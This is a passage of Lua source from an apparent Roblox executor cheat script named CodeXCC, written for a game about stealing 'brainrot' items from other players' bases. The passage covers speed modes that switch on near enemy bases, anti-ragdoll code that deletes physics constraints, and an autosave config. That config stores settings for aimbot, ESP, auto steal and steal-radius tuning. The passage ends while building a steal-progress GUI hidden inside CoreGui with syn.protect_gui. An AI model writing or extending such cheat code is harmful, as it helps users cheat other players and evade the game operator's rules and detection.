        if yourBase and yourBase:IsA("BillboardGui") then
            return yourBase.Enabled==true
        end
        local frame=sign and sign:FindFirstChild("SurfaceGui") and sign.SurfaceGui:FindFirstChild("Frame")
        local label=frame and frame:FindFirstChild("TextLabel")
        local owner=label and label.Text
        if owner and owner~="Empty Base" then
            owner=owner:gsub("'s [Bb]ase$",""):gsub("%s+$","")
        end
        return owner==LP.Name or owner==LP.DisplayName
    end

    local function isNearEnemyBase(range)
        range=tonumber(range) or _GACC.autoCarryEnemyBaseRange or 35
        local char=LP.Character
        local root=char and char:FindFirstChild("HumanoidRootPart")
        local plots=workspace:FindFirstChild("Plots")
        if not root or not plots then return false end
        local myPos=root.Position
        for _,plot in ipairs(plots:GetChildren()) do
            if plot:IsA("Model") and not isMyPlotByName(plot.Name) then
                local pos
                local ok,pivot=pcall(function() return plot:GetPivot().Position end)
                if ok and pivot then
                    pos=pivot
                else
                    local sign=plot:FindFirstChild("PlotSign")
                    if sign and sign:IsA("BasePart") then
                        pos=sign.Position
                    elseif sign then
                        local part=sign:FindFirstChildWhichIsA("BasePart",true)
                        if part then pos=part.Position end
                    end
                end
                if pos then
                    local flat=Vector3.new(myPos.X-pos.X,0,myPos.Z-pos.Z)
                    if flat.Magnitude<=range then return true end
                end
            end
        end
        return false
    end

    local function enableCarryModeOnly()
        -- Enemy Base Carry activates the Carry submode without changing the
        -- active speed family: standard becomes Carry, lagger becomes Lagger Carry.
        local laggerFamilyActive=laggerModeEnabled or laggerCarryActive
        if laggerFamilyActive then
            carrySpeedActive=false
            laggerModeEnabled=false
            laggerCarryActive=true
            _GACC.manualCarryMode=false
        else
            laggerModeEnabled=false
            laggerCarryActive=false
            carrySpeedActive=true
            _GACC.manualCarryMode=true
        end
        if refreshSpeedModeLabel then refreshSpeedModeLabel() end
        if _GACC.safeCarryVisual then pcall(function() _GACC.safeCarryVisual(carrySpeedActive) end) end
        if _GACC.safeLaggerVisual then pcall(function() _GACC.safeLaggerVisual(laggerModeEnabled) end) end
        if _GACC.safeLaggerCarryVisual then pcall(function() _GACC.safeLaggerCarryVisual(laggerCarryActive) end) end
        if mobBtnRefs.carrySpeed then pcall(function() mobBtnRefs.carrySpeed(true) end) end
        if mobBtnRefs.lagger then pcall(function() mobBtnRefs.lagger(laggerModeEnabled) end) end
        if mobBtnRefs.laggerCarry then pcall(function() mobBtnRefs.laggerCarry(laggerCarryActive) end) end
    end

    local function stopAutoCarryEnemyBase()
        if _GACC.autoCarryEnemyBaseConn then
            pcall(function() _GACC.autoCarryEnemyBaseConn:Disconnect() end)
            _GACC.autoCarryEnemyBaseConn=nil
        end
    end

    local function startAutoCarryEnemyBase()
        if _GACC.autoCarryEnemyBaseConn then return end
        local accumulator=0
        _GACC.autoCarryEnemyBaseConn=RunService.Heartbeat:Connect(function(dt)
            if not _GACC.autoCarryEnemyBaseEnabled then return end
            accumulator=accumulator+(dt or 0.016)
            if accumulator<0.2 then return end
            accumulator=0
            if carrySpeedActive or laggerCarryActive then return end
            if isNearEnemyBase(_GACC.autoCarryEnemyBaseRange) then
                enableCarryModeOnly()
            end
        end)
    end

    _GACC.startAutoCarryEnemyBase=startAutoCarryEnemyBase
    _GACC.stopAutoCarryEnemyBase=stopAutoCarryEnemyBase
    _GACC.isNearEnemyBase=isNearEnemyBase

    RunService.RenderStepped:Connect(function(dt)
        -- Auto Carry Speed: CodeXCC's carrying check word-for-word.
        if _GACC.autoCarrySpeedEnabled then
            local c=LP.Character
            if c then
                local carrying=LP:GetAttribute("Stealing")==true
                if not carrying then
                    for _,obj in ipairs(c:GetChildren()) do
                        if obj:IsA("Tool") and obj.Name:lower():find("brainrot") then carrying=true;break end
                    end
                end
                if carrying~=state.autoCarryLast then
                    state.autoCarryLast=carrying
                    setAutoCarryState(carrying)
                end
            end
        end

    end)
end)()

RunService.RenderStepped:Connect(applySpeed)

saveConfig=function()
    -- An older executor run can still have its five-second autosave task
    -- alive after this script is reloaded.  Only the current run may write
    -- the settings file, otherwise it can overwrite a newly loaded ESP state
    -- with the old run's disabled value.
    if _G.__CODEXCC_ACTIVE_INSTANCE~=_CODEXCC_INSTANCE then return end
    local function ks(e)
        if e and e.kb then return {kb=e.kb.Name,gp=e.gp and e.gp.Name}
        elseif e and e.gp then return {gp=e.gp.Name}
        else return {kb=nil,gp=nil} end
    end
    -- The settings UI is the authoritative bind store.  Older compatibility
    -- fields must read from it too, otherwise an autosave could write stale
    -- values from the unused legacy KB table over the user's last rebind.
    local function currentBind(action)
        return {
            kb=_GuiKeys and _GuiKeys[action] or nil,
            gp=_GACC.ControllerKeys and _GACC.ControllerKeys[action] or nil,
        }
    end
    local bindActions={"circle","aimbotV2","speed","carryMode","laggerToggle","guiHide","dropBrainrot","tpDown","instaReset","autoLeft","autoRight","batDesyncTp","shiftLock"}
    local function serializeBindMap(bindMap)
        local saved={}
        -- pairs() drops nil values, which previously let a cleared binding
        -- silently return to its default on the next execution.  Saving every
        -- action explicitly makes NONE durable.
        for _,action in ipairs(bindActions) do
            local keyCode=bindMap and bindMap[action]
            saved[action]=keyCode and keyCode.Name or "__NONE"
        end
        return saved
    end
    local cfg={normalSpeed=NS,carrySpeed=formatCarryDisplay(carryDisplayValue()),carrySpeedInternal=CS,carrySpeedScaleVersion=2,dropBrainrotKey=ks(currentBind("dropBrainrot")),autoLeftKey=ks(currentBind("autoLeft")),autoRightKey=ks(currentBind("autoRight")),autoBatKey=ks(currentBind("circle")),laggerToggleKey=ks(currentBind("laggerToggle")),tpFloorKey=ks(currentBind("tpDown")),instaResetKey=ks(currentBind("instaReset")),guiHideKey=ks(currentBind("guiHide")),speedToggleKey=ks(currentBind("speed")),grabRadius=STEAL_MODE_CONFIG.normal.radius,stealDuration=STEAL_MODE_CONFIG.normal.holdMax,stealMode=stealMode,antiRagdoll=antiRagdollEnabled,antiRagdollMode=antiRagdollMode,antiDie=antiDieEnabled,antiFling=antiFlingEnabled,galaxyEnabled=galaxyEnabled,galaxyGravityPercent=galaxyGravityPercent,espPlayers=espPlayersEnabled,espMode=espMode,espLines=espLinesEnabled,enemyAvatars=enemyAvatarsEnabled,autoStealEnabled=Steal.AutoStealEnabled,infiniteJump=infJumpEnabled,infJumpMode=infJumpMode,medusaCounter=medusaCounterEnabled,batCounter=batCounterEnabled,carrySpeedActive=carrySpeedActive,laggerModeEnabled=laggerModeEnabled,laggerCarryActive=laggerCarryActive,laggerSpeed=LAGGER_SPEED,laggerCarrySpeed=LAGGER_CARRY_SPEED,autoBat=autoBatEnabled,aimbotV2Enabled=aimbotV2Enabled,aimbotV2Speed=aimbotV2Speed,batV2Enabled=aimbotV2Enabled,batV2Speed=aimbotV2Speed,mirrorTpDownEnabled=mirrorTpDownEnabled,mirrorTPDownEnabled=mirrorTPDownEnabled,autoSwing=autoSwingEnabled,autoMoveSwingEnabled=autoMoveSwingEnabled,autoMoveSwingInterval=autoMoveSwingInterval,ragdollGui=ragdollGuiEnabled,introEnabled=introSoundEnabled,introSoundEnabled=introSoundEnabled,introSongIndex=introSongIndex,animEnabled=animEnabled,noCamCollisionEnabled=noCamCollisionEnabled,guiLocked=guiLocked,guiScaleValue=guiScaleValue,progressBarScaleValue=progressBarScaleValue,animationPack=_GACC.extras.getPack(),headlessEnabled=_GACC.extras.getHeadless(),korbloxEnabled=_GACC.extras.getKorblox(),bodyLockEnabled=_GACC.extras.getBodyLock(),bodyLockRadius=_GACC.extras.getBodyLockRadius(),autoResetOnDeath=_GACC.extras.getAutoReset(),keys=serializeBindMap(_GuiKeys)}
    cfg.antiLag=antiLagEnabled;cfg.stretchRez=stretchRezEnabled;cfg.autoTPEnabled=autoTPEnabled;cfg.autoTPHeight=autoTPHeight
    cfg.guiTransparencyEnabled=guiTransparencyEnabled;cfg.mobileButtonsEnabled=mobileButtonsEnabled;cfg.mobileButtonsLocked=mobileButtonsLocked
    cfg.mobileButtonsGrouped=_GACC.mobileButtonsGrouped;cfg.mobileButtonsSize=mobileButtonsSize;cfg.circleButtonsEnabled=circleButtonsEnabled
    cfg.autoSwitchSpeed=autoSwitchSpeedEnabled;cfg.fovValue=fovValue;cfg.perButtonDragEnabled=perButtonDragEnabled
    cfg.mobileButtonVisibility=mobileButtonVisibility;cfg.skyTheme=currentSkyTheme;cfg.medusaReset=medusaResetEnabled
    cfg.autoBatSpeed=autoBatSpeed
    cfg.afterDropActionEnabled=afterDropActionEnabled
    cfg.afterDropActionMode=afterDropActionMode
    cfg.stealModes={}
    for _,mode in ipairs({"normal","op","semiInsta"}) do
        local modeCfg=STEAL_MODE_CONFIG[mode]
        local savedMode={radius=modeCfg.radius,holdMin=modeCfg.holdMin,holdMax=modeCfg.holdMax,scanRadius=modeCfg.scanRadius,fireRadius=modeCfg.fireRadius,entryDelay=modeCfg.entryDelay,preset=modeCfg.preset}
        if mode~="semiInsta" then savedMode.duration=modeCfg.duration end
        cfg.stealModes[mode]=savedMode
    end
    cfg.blueBallsAura=blueBallsAuraEnabled
    cfg.blackBallsAura=blackBallsAuraEnabled
    cfg.greenHornAura=greenHornAuraEnabled
    cfg.voidHornAura=voidHornAuraEnabled
    cfg.pinkHornAura=pinkHornAuraEnabled
    cfg.infernoHornAura=infernoHornAuraEnabled
    cfg.codexBatSkin=codexBatSkin
    cfg.minecraftTextures=minecraftTexturesEnabled
    cfg.safeModeEnabled=_GACC.safeModeEnabled
    if stealBarFrame then
        local position=stealBarFrame.Position
        cfg.stealBarPosition={xScale=position.X.Scale,xOffset=position.X.Offset,yScale=position.Y.Scale,yOffset=position.Y.Offset}
    end
    cfg.autoCarrySpeedEnabled=_GACC.autoCarrySpeedEnabled
    cfg.autoCarryEnemyBase=_GACC.autoCarryEnemyBaseEnabled
    cfg.autoCarryEnemyBaseRange=_GACC.autoCarryEnemyBaseRange
    cfg.ragdollStealTimeEnabled=ragdollStealTimeEnabled
    cfg.antiE01=antiE01Enabled
    cfg.backgroundEnabled=backgroundEnabled
    cfg.backgroundIndex=backgroundIndex
    cfg.fallingStarsEnabled=fallingStarsEnabled
    cfg.backgroundStarsMode=backgroundStarsMode
    cfg.tabsLayout=tabsLayout
    cfg.controllerKeys=serializeBindMap(_GACC.ControllerKeys)
    cfg.opStealRange=STEAL_MODE_CONFIG.op.fireRadius
    cfg.opPrimeRange=STEAL_MODE_CONFIG.op.scanRadius
    cfg.opHoldMin=STEAL_MODE_CONFIG.op.holdMin
    cfg.opHoldMax=STEAL_MODE_CONFIG.op.holdMax
    cfg.mobileButtonPositions=_GACC.mobileButtonPositions
    cfg.mobileGroupPosition=_GACC.mobileGroupPosition
    if writefile then pcall(function() writefile("CodeXCC.json",HS:JSONEncode(cfg)) end) end
end

task.spawn(function()
    while _G.__CODEXCC_ACTIVE_INSTANCE==_CODEXCC_INSTANCE do
        task.wait(5)
        if _G.__CODEXCC_ACTIVE_INSTANCE==_CODEXCC_INSTANCE then saveConfig() end
    end
end)

local function resetAllSettings()
    NS=60;CS=30;LAGGER_SPEED=30;LAGGER_CARRY_SPEED=15;carrySpeedActive=false;_GACC.manualCarryMode=false;laggerModeEnabled=false;laggerCarryActive=false
    if _GACC.carrySpeedInputBox and _GACC.carrySpeedInputBox.Parent then _GACC.carrySpeedInputBox.Text="30" end
    autoSwitchSpeedEnabled=false;antiRagdollEnabled=false;antiRagdollMode="Splat";ragdollMovementLockUntil=0;antiDieEnabled=false;antiFlingEnabled=false;galaxyEnabled=false;galaxyGravityPercent=70;infJumpEnabled=false;infJumpMode="manual"
    blueBallsAuraEnabled=false;blackBallsAuraEnabled=false
    greenHornAuraEnabled=false;voidHornAuraEnabled=false;pinkHornAuraEnabled=false;infernoHornAuraEnabled=false
    stopBlueBallsAura();stopBlackBallsAura();_G.__CODEX_HORN_VISUALS_STOP()
    codexBatSkin="NONE";clearCodeXBatSkin()
    setMinecraftTextures(false)
    espPlayersEnabled=false;espLinesEnabled=false
    espMode="Off"
    medusaCounterEnabled=false;batCounterEnabled=false;unwalkEnabled=false
    autoLeftEnabled=false;autoRightEnabled=false;autoBatEnabled=false;autoBatSpeed=58;aimbotV2Enabled=false;aimbotV2Speed=58;mirrorTpDownEnabled=false;autoSwingEnabled=true;autoMoveSwingEnabled=false;afterDropActionEnabled=false;afterDropActionMode="Off"
    autoTPEnabled=false;autoTPHeight=20;antiLagEnabled=false;stretchRezEnabled=false
    Steal.AutoStealEnabled=false
    local normalStealCfg=STEAL_MODE_CONFIG.normal
    normalStealCfg.radius=60;normalStealCfg.holdMin=V3_HOLD_DURATION;normalStealCfg.holdMax=V3_HOLD_DURATION;normalStealCfg.scanRadius=60;normalStealCfg.fireRadius=60;normalStealCfg.entryDelay=0;normalStealCfg.duration=V3_HOLD_DURATION
    local opStealCfg=STEAL_MODE_CONFIG.op
    opStealCfg.radius=9;opStealCfg.holdMin=1.3;opStealCfg.holdMax=2.6;opStealCfg.scanRadius=80;opStealCfg.fireRadius=9;opStealCfg.entryDelay=0.3;opStealCfg.duration=2.6
    local semiInstaStealCfg=STEAL_MODE_CONFIG.semiInsta
    semiInstaStealCfg.radius=61;semiInstaStealCfg.holdMin=0;semiInstaStealCfg.holdMax=0;semiInstaStealCfg.scanRadius=61;semiInstaStealCfg.fireRadius=9;semiInstaStealCfg.entryDelay=0;semiInstaStealCfg.duration=1.3;semiInstaStealCfg.preset="73"
    stealMode="normal"
    syncActiveStealSettings()
    guiTransparencyEnabled=false;mobileButtonsEnabled=true;mobileButtonsLocked=true;_GACC.mobileButtonsGrouped=false;mobileButtonsSize=64
    _GACC.mobileButtonPositions={}
    _GACC.mobileGroupPosition={x=.86,y=.5}
    perButtonDragEnabled=false;mobileButtonVisibility={reset=true,tpDown=true,drop=true,autoRight=true,autoLeft=true,desync=true,aimbot=true,lagger=true,laggerCarry=true,carry=true}
    circleButtonsEnabled=false;uiLocked=false;fovValue=80;fovIndex=1;currentSkyTheme="Night"
    tabsLayout="SIDEBAR"
    if stealBarFrame then stealBarFrame.Position=UDim2.new(.5,0,.86,0) end
    introSoundEnabled=true;introSongIndex=1;guiLocked=false;guiScaleValue=1.02;progressBarScaleValue=.83
    noCamCollisionEnabled=false
    if noCamCollisionConn then noCamCollisionConn:Disconnect();noCamCollisionConn=nil end
    for part,original in pairs(noCamCollisionParts) do
        pcall(function() if part and part.Parent then part.LocalTransparencyModifier=original end end)
    end
    noCamCollisionParts={}
    _GACC.safeModeEnabled=false;_GACC.safeModeActive=false;_GACC.autoCarrySpeedEnabled=false;_GACC.autoCarryEnemyBaseEnabled=false;_GACC.autoCarryEnemyBaseRange=35;if _GACC.disableAutoCarry then _GACC.disableAutoCarry() end;if _GACC.stopAutoCarryEnemyBase then _GACC.stopAutoCarryEnemyBase() end
    ragdollStealTimeEnabled=false;ragdollStealPaused=false;backgroundEnabled=true;backgroundIndex=1;setBackgroundStarsMode("Default");setFallingStarsEnabled(true)
    _GACC.extras.reset(LP.Character)
    KB.DropBrainrot={kb=nil,gp=nil};KB.AutoLeft={kb=nil,gp=nil};KB.AutoRight={kb=nil,gp=nil}
    KB.AutoBat={kb=nil,gp=nil};KB.TPFloor={kb=nil,gp=nil};KB.InstaReset={kb=nil,gp=nil}
    KB.GuiHide={kb=nil,gp=nil};KB.SpeedToggle={kb=nil,gp=nil};KB.LaggerToggle={kb=nil,gp=nil}
    if refreshSpeedModeLabel then refreshSpeedModeLabel() end
    if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(carrySpeedActive) end
    if mobBtnRefs.lagger then mobBtnRefs.lagger(laggerModeEnabled) end
    if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end
    if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end
    if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end
    if aimbotV2SetVisual then aimbotV2SetVisual(false) end
    if mirrorTpDownSetVisual then mirrorTpDownSetVisual(false) end
    if _GACC.safeModeVisual then _GACC.safeModeVisual(false) end
    if _GACC.autoCarryVisual then _GACC.autoCarryVisual(false) end
    if _GACC.autoCarrySpeedVisual then _GACC.autoCarrySpeedVisual(false) end
    if _GACC.autoCarryEnemyBaseVisual then _GACC.autoCarryEnemyBaseVisual(false) end
    stopBatAimbot();if stopAimbotV2 then stopAimbotV2() end;if stopMirrorTpDown then stopMirrorTpDown() end;stopAutoSteal();stopAutoLeft();stopAutoRight();stopAntiRagdoll();stopAntiDie();stopAntiFling();stopGalaxy();stopAntiE01();stopAutoTP();stopHoldInfJump();stopBoxESP();stopESPLines();if espModeSetVisual then espModeSetVisual("Off") end;if espLinesSetVisual then espLinesSetVisual(false) end;stopEnemyAvatars();if _GACC.applyTabsLayout then _GACC.applyTabsLayout("SIDEBAR",true) end;applyBackgroundImage();if _GACC.refreshBackgroundSelection then _GACC.refreshBackgroundSelection() end
    if stretchRezEnabled then disableStretchRez() end;if antiLagEnabled then disableAntiLag() end;saveConfig()
end

local setInfJumpVisual,setAntiRagVisual,setMedusaVisual,setUnwalkVisual

refreshSpeedModeLabel=function()
    if modeValLbl then
        if laggerCarryActive then modeValLbl.Text="Lagger Carry"
        elseif laggerModeEnabled then modeValLbl.Text="Lagger"
        elseif carrySpeedActive then modeValLbl.Text="Carry"
        else modeValLbl.Text="Normal" end
    end
    if laggerModePillRef and laggerModePillRef.pill and laggerModePillRef.dot then
        local pill=laggerModePillRef.pill;local dot=laggerModePillRef.dot;local on=laggerModeEnabled
        local WHITE=Color3.fromRGB(255,255,255);local OFF=Color3.fromRGB(46,24,38);local GRAY=Color3.fromRGB(180,150,165)
        TweenService:Create(pill,TweenInfo.new(0.16,Enum.EasingStyle.Quad),{BackgroundColor3=on and WHITE or OFF}):Play()
        TweenService:Create(dot,TweenInfo.new(0.16,Enum.EasingStyle.Back),{Position=on and UDim2.new(1,-13,0.5,-5) or UDim2.new(0,3,0.5,-5),BackgroundColor3=on and Color3.fromRGB(30,30,30) or GRAY}):Play()
    end
    if carryModePillRef and carryModePillRef.pill and carryModePillRef.dot then
        local pill=carryModePillRef.pill;local dot=carryModePillRef.dot;local on=carrySpeedActive
        local WHITE=Color3.fromRGB(255,255,255);local OFF=Color3.fromRGB(46,24,38);local GRAY=Color3.fromRGB(180,150,165)
        TweenService:Create(pill,TweenInfo.new(0.16,Enum.EasingStyle.Quad),{BackgroundColor3=on and WHITE or OFF}):Play()
        TweenService:Create(dot,TweenInfo.new(0.16,Enum.EasingStyle.Back),{Position=on and UDim2.new(1,-13,0.5,-5) or UDim2.new(0,3,0.5,-5),BackgroundColor3=on and Color3.fromRGB(30,30,30) or GRAY}):Play()
    end
end

toggleLaggerMode=function()
    -- Switch speed families while preserving the current Normal/Carry submode.
    local laggerFamilyActive=laggerModeEnabled or laggerCarryActive
    local carrySubmode=carrySpeedActive or laggerCarryActive
    if laggerFamilyActive then
        laggerModeEnabled=false
        laggerCarryActive=false
        carrySpeedActive=carrySubmode
        _GACC.manualCarryMode=carrySpeedActive
    else
        carrySpeedActive=false
        _GACC.manualCarryMode=false
        laggerCarryActive=carrySubmode
        laggerModeEnabled=not carrySubmode
    end
    refreshSpeedModeLabel()
    if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(carrySpeedActive or laggerCarryActive) end
    if mobBtnRefs.laggerCarry then mobBtnRefs.laggerCarry(laggerCarryActive) end
    if _GACC.safeCarryVisual then _GACC.safeCarryVisual(carrySpeedActive) end
    if _GACC.safeLaggerCarryVisual then _GACC.safeLaggerCarryVisual(laggerCarryActive) end
    if mobBtnRefs.lagger then mobBtnRefs.lagger(laggerModeEnabled) end
    if _GACC.safeLaggerVisual then _GACC.safeLaggerVisual(laggerModeEnabled) end
end

;(function()
    local resetCooldown=0

    local function forceReset()
        local char=LP.Character
        if not char then return end
        local hum=char:FindFirstChildOfClass("Humanoid")
        local root=char:FindFirstChild("HumanoidRootPart")
        if not hum or not root or hum.Health<=0 then return end

        pcall(function()
            hum:ChangeState(Enum.HumanoidStateType.GettingUp)
            root.Velocity=Vector3.zero
            root.RotVelocity=Vector3.zero
            root.AssemblyLinearVelocity=Vector3.zero
            root.AssemblyAngularVelocity=Vector3.zero

            for _,obj in ipairs(char:GetDescendants()) do
                if obj:IsA("Motor6D") then obj.Enabled=true end
                if obj:IsA("Constraint") then obj.Enabled=true end
            end

            if workspace.CurrentCamera then workspace.CurrentCamera.CameraSubject=hum end

            local playerModule=LP:FindFirstChild("PlayerScripts") and LP.PlayerScripts:FindFirstChild("PlayerModule")
            local controlModule=playerModule and playerModule:FindFirstChild("ControlModule")
            if controlModule then
                local controls=require(controlModule)
                if controls then controls:Enable() end
            end

            hum.AutoRotate=true
            hum.PlatformStand=false
            hum.Sit=false
        end)
    end

    startAntiRagdoll=function()
        if Conns.antiRag then return end
        antiRagdollEnabled=true
        Conns.antiRag=RunService.Heartbeat:Connect(function()
            if not antiRagdollEnabled then return end
            local char=LP.Character
            if not char then return end
            local hum=char:FindFirstChildOfClass("Humanoid")
            if not hum or hum.Health<=0 then return end

            local state=hum:GetState()
            local ragdolled=(state==Enum.HumanoidStateType.Physics or state==Enum.HumanoidStateType.Ragdoll or state==Enum.HumanoidStateType.FallingDown)
            if antiRagdollMode=="No Splat" then
                if ragdolled then
                    local now=tick()
                    if now-resetCooldown>.15 then
                        resetCooldown=now
                        forceReset()
                    end
                end
                return
            end

            local root=char:FindFirstChild("HumanoidRootPart")
            if not root then return end
            local endTime=LP:GetAttribute("RagdollEndTime")
            if endTime and (endTime-workspace:GetServerTimeNow())>0 then
                ragdolled=true
            end
            if ragdolled then
                -- Splat recovery is immediate: do not anchor or suppress
                -- movement for the old three-second recovery window.
                ragdollMovementLockUntil=0
                pcall(function() LP:SetAttribute("RagdollEndTime",workspace:GetServerTimeNow()) end)
                for _,obj in ipairs(char:GetDescendants()) do
                    if obj:IsA("BallSocketConstraint") or (obj:IsA("Attachment") and obj.Name:find("RagdollAttachment")) then
                        obj:Destroy()
                    end
                end
                for _,obj in ipairs(char:GetDescendants()) do
                    if obj:IsA("Motor6D") and obj.Enabled==false then obj.Enabled=true end
                end
                if hum.Health>0 then hum:ChangeState(Enum.HumanoidStateType.Running) end
                if workspace.CurrentCamera then workspace.CurrentCamera.CameraSubject=hum end
                root.Anchored=false
                root.AssemblyLinearVelocity=Vector3.zero
                root.AssemblyAngularVelocity=Vector3.zero
            end
        end)
    end

    stopAntiRagdoll=function()
        antiRagdollEnabled=false
        ragdollMovementLockUntil=0
        if Conns.antiRag then
            Conns.antiRag:Disconnect()
            Conns.antiRag=nil
        end
    end
end)()

startUnwalk=function()
    local c=LP.Character;if not c then return end;local hum=c:FindFirstChildOfClass("Humanoid")
    if hum then for _,t in ipairs(hum:GetPlayingAnimationTracks()) do t:Stop() end end
    local anim=c:FindFirstChild("Animate");if anim then unwalkSavedAnimate=anim:Clone();anim:Destroy() end
end

stopUnwalk=function() local c=LP.Character;if c and unwalkSavedAnimate then unwalkSavedAnimate:Clone().Parent=c;unwalkSavedAnimate=nil end end

local function enableNoCamCollision()
    noCamCollisionEnabled=true
    if noCamCollisionConn then noCamCollisionConn:Disconnect() end
    noCamCollisionConn=RunService.RenderStepped:Connect(function()
        if not noCamCollisionEnabled then return end
        local cam=workspace.CurrentCamera
        local char=LP.Character
        local root=char and char:FindFirstChild("HumanoidRootPart")
        if not cam or not char or not root then return end
        local target=root.Position+Vector3.new(0,1.5,0)
        local origin=cam.CFrame.Position
        local remaining=target-origin
        if remaining.Magnitude<.3 then return end
        local params=RaycastParams.new()
        params.FilterType=Enum.RaycastFilterType.Exclude
        params.FilterDescendantsInstances={char}
        params.IgnoreWater=true
        local hit={}
        for _=1,12 do
            if remaining.Magnitude<.2 then break end
            local result=workspace:Raycast(origin,remaining,params)
            if not result then break end
            local part=result.Instance
            if part and part:IsA("BasePart") and not part:IsDescendantOf(char) then
                hit[part]=true
                if noCamCollisionParts[part]==nil then noCamCollisionParts[part]=part.LocalTransparencyModifier end
                part.LocalTransparencyModifier=1
            end
            origin=result.Position+remaining.Unit*.02
            remaining=target-origin
        end
        for part,original in pairs(noCamCollisionParts) do
            if not hit[part] then
                pcall(function() if part and part.Parent then part.LocalTransparencyModifier=original end end)
                noCamCollisionParts[part]=nil
            end
        end
    end)
end

local function disableNoCamCollision()
    noCamCollisionEnabled=false
    if noCamCollisionConn then noCamCollisionConn:Disconnect();noCamCollisionConn=nil end
    for part,original in pairs(noCamCollisionParts) do
        pcall(function() if part and part.Parent then part.LocalTransparencyModifier=original end end)
    end
    noCamCollisionParts={}
end
_G.__CODEX_NOCAM_TEARDOWN=disableNoCamCollision

-- Pick a layout once at execution: Delta/mobile gets a compact touch-friendly UI,
-- while keyboard/mouse players get a larger PC layout.
local DEVICE_IS_MOBILE=UIS.TouchEnabled and not UIS.KeyboardEnabled
local GUI_WIDTH=DEVICE_IS_MOBILE and 330 or 420
local GUI_HEIGHT=DEVICE_IS_MOBILE and 500 or 550
local GUI_SCALE=DEVICE_IS_MOBILE and .82 or .95

local function createStealBar()
    for _,n in ipairs({"MoveeStealBar"}) do
        local old=game:GetService("CoreGui"):FindFirstChild(n);if old then old:Destroy() end
        local pgui=LP:FindFirstChild("PlayerGui");if pgui then local o=pgui:FindFirstChild(n);if o then o:Destroy() end end
    end
    -- Size the bar for the actual device instead of using one cramped size
    -- everywhere.  Delta/mobile gets a compact touch-friendly bar, while PC
    -- users get a wider, easier-to-read status bar.
    local camera=workspace.CurrentCamera
    local function viewportWidth()
        local c=workspace.CurrentCamera or camera
        local v=c and c.ViewportSize
        return (v and v.X) or (DEVICE_IS_MOBILE and 390 or 1280)
    end
    local compactLayout=DEVICE_IS_MOBILE or viewportWidth()<=700
    -- Match Adapt's compact 324x56 steal bar on every device.  The internal
    -- scale keeps it readable on narrow touch screens without changing the
    -- layout or the player card position.
    local SB_W=324
    local SB_H=56
    local stealGui=Instance.new("ScreenGui");stealGui.Name="MoveeStealBar";stealGui.ResetOnSpawn=false;stealGui.IgnoreGuiInset=true;stealGui.DisplayOrder=8
    pcall(function() if syn and syn.protect_gui then syn.protect_gui(stealGui) end end)
    if not pcall(function() stealGui.Parent=game:GetService("CoreGui") end) then stealGui.Parent=LP:WaitForChild("PlayerGui") end

    
    stealBarFrame=Instance.new("Frame",stealGui)
    stealBarFrame.Size=UDim2.new(0,SB_W,0,SB_H)
    stealBarFrame.AnchorPoint=Vector2.new(.5,.5);stealBarFrame.Position=UDim2.new(0.5,0,0.86,0)
    stealBarFrame.BackgroundColor3=Color3.fromRGB(9,9,15)
    stealBarFrame.BackgroundTransparency=0.04
    stealBarFrame.BorderSizePixel=0; stealBarFrame.ZIndex=20; stealBarFrame.ClipsDescendants=true
    Instance.new("UICorner",stealBarFrame).CornerRadius=UDim.new(0,10)
    local mobileStealScale=Instance.new("UIScale",stealBarFrame);mobileStealScale.Scale=(compactLayout and .92 or 1)*progressBarScaleValue
    local function updateStealBarLayout()
        if not stealBarFrame or not stealBarFrame.Parent then return end
        local compact=DEVICE_IS_MOBILE or viewportWidth()<=700
        stealBarFrame.Size=UDim2.fromOffset(SB_W,SB_H)
        mobileStealScale.Scale=(compact and .92 or 1)*progressBarScaleValue
    end
    _GACC.applyProgressBarScale=updateStealBarLayout
    updateStealBarLayout()
    if camera then
        camera:GetPropertyChangedSignal("ViewportSize"):Connect(updateStealBarLayout)
    end
    workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(updateStealBarLayout)
    local sbStroke=Instance.new("UIStroke",stealBarFrame)
    sbStroke.Color=Color3.fromRGB(48,50,64); sbStroke.Thickness=1.2; sbStroke.Transparency=0
    local sbBgGrad=Instance.new("UIGradient",stealBarFrame)
    sbBgGrad.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,Color3.fromRGB(17,17,25)),ColorSequenceKeypoint.new(0.55,Color3.fromRGB(9,9,15)),ColorSequenceKeypoint.new(1,Color3.fromRGB(5,5,10))})
    sbBgGrad.Rotation=18
    -- Keep the always-on Matrix characters inside the steal progress bar too.
    -- They render behind the status text and avatar and are clipped to the bar.
    addBackgroundStarsLayer(stealBarFrame,"CodeXStealBarMatrix",20)
    local stealWhiteGlow=Instance.new("Frame",stealBarFrame)
    stealWhiteGlow.Name="StealWhiteGlow"
    stealWhiteGlow.Size=UDim2.fromScale(1,1)
    stealWhiteGlow.BackgroundColor3=Color3.fromRGB(255,255,255)
    stealWhiteGlow.BackgroundTransparency=1
    stealWhiteGlow.BorderSizePixel=0
    stealWhiteGlow.ZIndex=21
    Instance.new("UICorner",stealWhiteGlow).CornerRadius=UDim.new(0,10)
    local stealWhiteGradient=Instance.new("UIGradient",stealWhiteGlow)
    stealWhiteGradient.Rotation=90
    stealWhiteGradient.Transparency=NumberSequence.new({
        NumberSequenceKeypoint.new(0,0.55),
        NumberSequenceKeypoint.new(0.45,0.15),
        NumberSequenceKeypoint.new(1,0.65),
    })
    local sideAccent=Instance.new("Frame",stealBarFrame)
    sideAccent.Size=UDim2.new(0,2,0,24); sideAccent.Position=UDim2.new(0,0,0.5,-12)
    sideAccent.BackgroundColor3=_GACC.accent; sideAccent.BorderSizePixel=0; sideAccent.ZIndex=22
    Instance.new("UICorner",sideAccent).CornerRadius=UDim.new(0,2)

    
    local dot=Instance.new("Frame",stealBarFrame)
    dot.Size=UDim2.new(0,6,0,6); dot.Position=UDim2.new(0,12,0,11)
    dot.BackgroundColor3=Color3.fromRGB(55,58,75); dot.BorderSizePixel=0; dot.ZIndex=22
    Instance.new("UICorner",dot).CornerRadius=UDim.new(0,4)

    
    local stealLbl=Instance.new("TextLabel",stealBarFrame)
    stealLbl.Size=UDim2.new(0,105,0,16); stealLbl.Position=UDim2.new(0,56,0,5)
    stealLbl.BackgroundTransparency=1; stealLbl.Text="AUTO STEAL"
